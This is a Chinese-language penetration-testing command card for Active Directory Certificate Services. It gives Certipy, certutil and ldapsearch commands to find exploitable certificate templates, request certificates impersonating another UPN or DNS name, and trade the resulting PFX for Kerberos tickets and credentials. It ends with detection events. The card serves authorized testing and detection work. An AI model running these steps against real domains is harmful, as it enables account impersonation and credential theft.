# ADCS 证书服务枚举与请求命令（R-WIN-19）

- 服务：Active Directory 证书服务（ADCS）HTTP/RPC 与 LDAP 枚举 ｜ 端口：80/tcp、443/tcp（Web Enrollment/HTTPS）、135/tcp（RPC）、389/636/tcp（LDAP/LDAPS）、445/tcp（SMB） ｜ 动作：枚举证书模板与 CA 配置、查找可滥用模板、申请/下载证书并核对账户与权限 ｜ 工具：`certipy-ad`（Certipy v5.1.0）、`certutil.exe`、`Get-CACrlDistributionPoint`（如存在）、`ldapsearch` ｜ 适用系统与版本：Kali Linux Certipy v5.1.0；Windows 10/11/Server 内置 `certutil.exe`；OpenLDAP `ldapsearch` 2.6.14 ｜ 前提：已获授权 ADCS 测试范围；域账户或可用的证书申请身份；目标 CA、LDAP 与 RPC 端口可达 ｜ 占位符：`<DC>`、`<DOMAIN>`、`<USER>`、`<PASSWORD>`、`<NTHASH>`、`<CA_NAME>`、`<TEMPLATE>`、`<OUTPUT_PREFIX>`、`<UPN>`、`<DNS_NAME>`、`<CERT_FILE>` ｜ 证据状态：文档核对

## Certipy 枚举与配置读取

`certipy-ad find -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC> -stdout -vulnerable`
条件：Linux 客户端已安装 Certipy v5.1.0，已获授权账户可查询目录与 ADCS 对象时使用。
作用：枚举 CA、证书模板及 `msPKI-*` 属性，输出可滥用模板和 ESC 分类；`-stdout` 便于直接查看。
`certipy-ad find -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC> -json -output <OUTPUT_PREFIX>`
条件：需要保存可复核的 JSON 结果和报告文件时使用。
作用：把枚举结果写入指定前缀的 JSON/文本输出，便于与工单证据对比；注意报告中包含内部目录信息。
`certipy-ad find -u '<USER>@<DOMAIN>' -hashes :<NTHASH> -dc-ip <DC> -ldap-scheme ldaps -stdout`
条件：已持有有效 NTLM 哈希且 DC 要求 LDAPS 或 LDAP 签名时使用。
作用：以哈希认证通过 LDAPS 查询 ADCS 对象；LDAPS 端口通常为 636/tcp。
`certipy-ad find -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC> -dc-only -stdout`
条件：只需检查域控证书相关配置而不遍历其他对象时使用。
作用：缩小查询范围并减少目录查询量。

## 证书请求与认证测试

`certipy-ad req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC> -ca '<CA_NAME>' -template '<TEMPLATE>' -upn '<UPN>' -out <OUTPUT_PREFIX>`
条件：已获授权 CA 靶场，发现模板可控且需要验证证书申请路径时使用。
作用：向指定 CA 提交证书请求并保存 PFX；应严格限制在授权的测试模板和测试账户。
`certipy-ad req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC> -ca '<CA_NAME>' -template '<TEMPLATE>' -dns '<DNS_NAME>' -retrieve -out <OUTPUT_PREFIX>`
条件：模板允许 SAN/主体可控且需要下载已签发证书时使用。
作用：请求带指定 DNS 名称的证书并尝试下载；仅用于授权靶场验证。
`certipy-ad auth -pfx '<OUTPUT_PREFIX>.pfx' -dc-ip <DC>`
条件：已经取得授权测试用 PFX，需要验证证书能否换取 Kerberos 票据时使用。
作用：以客户端证书认证到域控并显示或导出后续凭据；PFX 口令不要写入日志或命令行历史。
`certipy-ad shadow list -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC>`
条件：需要核对目标账户 Key Credential（Shadow Credentials）状态时使用。
作用：列出账户已有关联的 Key Credential 信息，用于授权测试中的只读检查。

## Windows 原生证书服务检查

`certutil -config "<CA_NAME>" -catemplates`
条件：Windows 主机已安装证书客户端工具，已获授权访问目标 CA 且知晓 CA 配置字符串时使用。
作用：列出 CA 上的证书模板；配置字符串一般由 CA 主机名和 CA 名称组成，需按实际环境替换 `<CA_NAME>`。
`certutil -dump '<CERT_FILE>'`
条件：需要离线核对已获取证书的主体、SAN、EKU 与有效期时使用。
作用：打印证书字段用于判断是否可以用于客户端认证或服务身份。
`icacls '%SystemRoot%\System32\CertSrv\CertEnroll'`
条件：本地或远程主机已获授权，需要检查证书发布目录的 ACL 时使用。
作用：查看 CertEnroll 共享/目录权限，辅助判断是否存在未授权写入或读取风险。
`ldapsearch -x -H ldap://<DC> -D '<USER>@<DOMAIN>' -w '<PASSWORD>' -b 'CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>' '(objectClass=pKIEnrollmentService)'`
条件：Linux 客户端需要直接通过 LDAP 查询企业 CA 配置对象时使用。
作用：读取 `pKIEnrollmentService` 对象；DN 中 `DC=` 部分应由实际域 DN 替换。

## 本机测量与判读说明

本机 WSL Kali 已核对 `certipy-ad --version` 为 `Certipy v5.1.0`，顶层子命令为 `account,auth,ca,cert,find,parse,forge,relay,req,shadow,template`；已核对 `find -h`、`req -h`、`auth -h`、`shadow -h`、`ca -h`、`template -h`、`relay -h` 的选项。注意本机命令名为 `certipy-ad`，没有 `certipy` 或 `certipy rbcd` 别名；证书申请、认证、Shadow 与 RBCD 操作必须仅在授权的 ADCS/域靶场执行。`certutil.exe` 已确认存在，Windows 本机未安装 ADCS 服务，未执行真实 CA 枚举。

## 预期输出与失败分支

- `Could not connect to 'ldap://...'`、`LDAPSimpleBindFailed` 或 `LDAPInvalidCredentialsResult`：DC/LDAP 不可达、账户口令错误或 LDAP signing/通道绑定要求未满足；尝试 `-ldap-scheme ldaps` 并核对证书信任。
- `Certificate templates not found` 或无可滥用模板：账户缺少目录读取权限、查询范围过窄、ADCS 未安装或当前模板没有匹配的 ESC 条件。
- `CERTSRV_E_...`、`RPC_S_SERVER_UNAVAILABLE`、`could not connect to CA`：CA 名错误、CA 服务不可达、RPC/DCOM 被防火墙限制或证书请求端点未授权。
- `Failed to retrieve certificate`：`-retrieve` 不被策略允许、CA 未签发、证书下载权限不足或端口不可达。
- `PFX password` 相关错误：PFX 口令与申请时参数不一致或输出文件不完整；不要回显口令。
- `certutil` 报 `The specified configuration string is not valid`：`-config` 的 CA 主机名与 CA 名称格式不匹配，需向授权管理员核对。

## 对应检测观测

- 目录与 ADCS：DC 上对 `CN=Public Key Services`、`pKIEnrollmentService`、`msPKI-Certificate-Template` 等对象的 LDAP 查询；4662 目录对象访问、5136 属性变更和 LDAP 查询日志。
- 证书服务：CA 上的证书请求、签发、拒绝、模板枚举与 HTTP/RPC 端点访问（CertSrv 日志、IIS 日志、Windows 事件 4886/4887/4888 等证书服务事件）。
- 认证：证书认证到域控可能产生 4624/4768/4769/4771 及 PKINIT 相关事件；新 PFX 或 Key Credential 出现后关注同账户的异常票据请求与登录源。
- 端点：`certify.exe`、`certipy-ad`、`certutil.exe` 进程与命令行参数；PowerShell 脚本块日志和 EDR 对证书请求文件、PFX 导出及 CertEnroll 目录写入的监控。

## 来源与许可

- Certipy v5.1.0（WSL Kali 本机安装）：`certipy-ad --version`、`find/req/auth/shadow/ca/template/relay/account/cert -h` 输出核对（2026-12-23）；ESC 分类与证书申请流程参考 Certipy 项目文档。
- Microsoft `certutil` 文档与 Windows 10 Pro 本机工具存在性检查（2026-12-23）；本机未安装 ADCS，未执行真实 CA 请求。
- OpenLDAP `ldapsearch` 2.6.14 帮助核对；ADCS 配置对象查询需在授权域环境验证。
- 相关导航：[Windows 横向命令卡](README.md) ｜ [RBCD 与 Shadow Credentials](RBCD与ShadowCredentials.md) ｜ [Kerberos 攻击命令](Kerberos攻击命令.md) ｜ [横向检测映射](../../检测映射.md) ｜ [Windows 日志分析](../../../../../检测响应/Windows日志分析/README.md) ｜ [RED-HANDOFF](../../../../../../RED-HANDOFF.md)
- 许可：Certipy 按其项目许可；Microsoft 文档按 CC BY 4.0；本卡仅用于已授权测试与防御验证。
